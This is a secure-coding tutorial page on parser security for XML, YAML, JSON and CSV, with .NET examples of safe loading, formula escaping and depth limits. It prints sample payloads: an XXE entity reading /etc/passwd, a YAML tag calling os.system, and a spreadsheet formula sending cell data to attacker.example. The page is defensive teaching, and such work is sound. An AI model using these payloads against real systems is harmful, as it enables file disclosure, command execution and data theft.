[← Structured Data File Formats](../README.md) | [Next page: Beyond text formats →](12-Beyond-Text-Formats.md)

# Security

A parser runs on whatever text it is given. If that text comes from a user, an upload, or another company, treat it as **untrusted input**. The formats with the most features carry the most risk.

- [XML entities](#xml-entities)
- [YAML tags that create objects](#yaml-tags-that-create-objects)
- [Type names in JSON](#type-names-in-json)
- [Duplicate keys](#duplicate-keys)
- [CSV formula injection](#csv-formula-injection)
- [Running out of memory](#running-out-of-memory)
- [Checklist](#checklist)

## XML entities

XML documents may begin with a **DTD** (Document Type Definition), an older kind of schema. A DTD can define **entities**, which are named pieces of text that get inserted wherever they are referenced. Two attacks use them.

**XXE (XML External Entity).** An entity can point to a file or web address, and the parser fetches it:

```xml
<!DOCTYPE order [ <!ENTITY secret SYSTEM "file:///etc/passwd"> ]>
<order>&secret;</order>
```

If the program shows the value to the sender, the attacker has just read a file from your server.

**Billion laughs.** Entities can refer to other entities. If each level repeats the one before it ten times, nine levels turn a small file into a billion copies, and the parser runs out of memory. This is called **entity expansion**.

Here is how modern .NET handles a DTD:

```csharp
using System.Xml;
using System.Xml.Linq;

string xml = """<!DOCTYPE order [ <!ENTITY e "from the DTD"> ]><order>&e;</order>""";

// XmlReader refuses any DTD by default.
try
{
    using XmlReader reader = XmlReader.Create(new StringReader(xml));
    XDocument.Load(reader);
}
catch (XmlException)
{
    Console.WriteLine("XmlReader: rejected");
}

// XDocument.Parse processes the DTD, within limits.
Console.WriteLine($"XDocument.Parse: {XDocument.Parse(xml).Root!.Value}");

// Output:
// XmlReader: rejected
// XDocument.Parse: from the DTD
```

`XDocument.Parse` and `XmlDocument` don't fetch external files by default, and they stop entity expansion at a limit. They still accept the DTD, though. For untrusted XML, create an `XmlReader` with default settings and load from that, as in the first half of the example.

**What makes it unsafe:** setting `DtdProcessing = DtdProcessing.Parse` or assigning an `XmlUrlResolver`.

## YAML tags that create objects

A YAML **tag** (`!!something`) states a value's type. Some parsers let a tag name *any* class in the program, and will then create that object. An attacker picks a class whose creation does something harmful, such as running a command:

```yaml
!!python/object/apply:os.system ["echo attacked"]
```

| Library | Safe way to load |
| --- | --- |
| YamlDotNet | `Deserialize<YourType>()`. It rejects unknown tags unless you register them |
| PyYAML | `yaml.safe_load()`. Never use `yaml.unsafe_load()` on untrusted files |

YAML aliases can also be used for a billion-laughs attack. Limit the size of the input, and prefer JSON for data from strangers.

## Type names in JSON

JSON itself is harmless, but some libraries can store a .NET type name inside it and create that type when reading. This has the same danger as YAML tags.

- **Newtonsoft.Json:** leave `TypeNameHandling` at its default, `None`.
- **System.Text.Json:** creates only the types that you list with `[JsonDerivedType]`, so it is safe by design.

## Duplicate keys

When a key appears twice, different parsers keep different values. If one system checks the data and another uses it, an attacker can show each of them a different value. The [JSON page](02-JSON.md#duplicate-keys) shows how to reject duplicates. In YamlDotNet, use `WithDuplicateKeyChecking()`.

## CSV formula injection

A spreadsheet treats a cell that starts with `=`, `+`, `-`, or `@` as a formula. If users can choose their own display name, one of them could choose this:

```text
=HYPERLINK("https://attacker.example/?d="&A1,"Click here")
```

When a colleague opens your export, the cell becomes a link that sends another cell's contents to the attacker. Quoting the field doesn't help, because the spreadsheet removes the quotes first.

CsvHelper can make such text harmless:

```csharp
// Package: CsvHelper (current versions; the API changed in 34)
using CsvHelper;

var text = new StringWriter();
using (var writer = CsvWriter.Create(text, new CsvWriterOptions { Injection = CsvInjection.Escape }))
{
    writer.WriteField("=1+2");
    writer.WriteField(-5);
    writer.EndRecord();
}
Console.Write(text);

// Output:
// "'=1+2",-5
```

The added `'` tells the spreadsheet to treat the cell as text. The number was left alone. The cost is that a program reading the file sees the extra character, so use this only for files that people will open in a spreadsheet.

## Running out of memory

Even a simple format can be used for a **denial of service** attack, which means overloading a program so that nobody else can use it.

- **Huge files.** Limit the upload size before you parse, and stream instead of loading everything.
- **Deep nesting.** Thousands of `[` characters can exhaust the stack in parsers that call themselves for each level. `System.Text.Json` stops at 64 levels by default:

```csharp
using System.Text.Json;

string deep = new string('[', 65) + new string(']', 65);
try
{
    JsonDocument.Parse(deep);
}
catch (JsonException)
{
    Console.WriteLine("Too deep");
}

// Output:
// Too deep
```

- **Compressed files.** A small `.gz` file can expand to gigabytes. Count the bytes as you decompress, and stop at a limit.

## Checklist

- [ ] Limit the size of the input before parsing.
- [ ] Parse into specific types, not "whatever the file says".
- [ ] Validate values after parsing: ranges, lengths, and allowed options.
- [ ] For XML, reject DTDs.
- [ ] For YAML, use the safe loader and turn on duplicate key checking.
- [ ] For JSON from outside, consider `JsonSerializerOptions.Strict`.
- [ ] For CSV that people will open in a spreadsheet, neutralize formulas.
- [ ] Create output with a library, never by joining strings.
- [ ] Keep secrets out of files that are committed to Git.
- [ ] Keep parser packages up to date.

[← Structured Data File Formats](../README.md) | [Next page: Beyond text formats →](12-Beyond-Text-Formats.md)
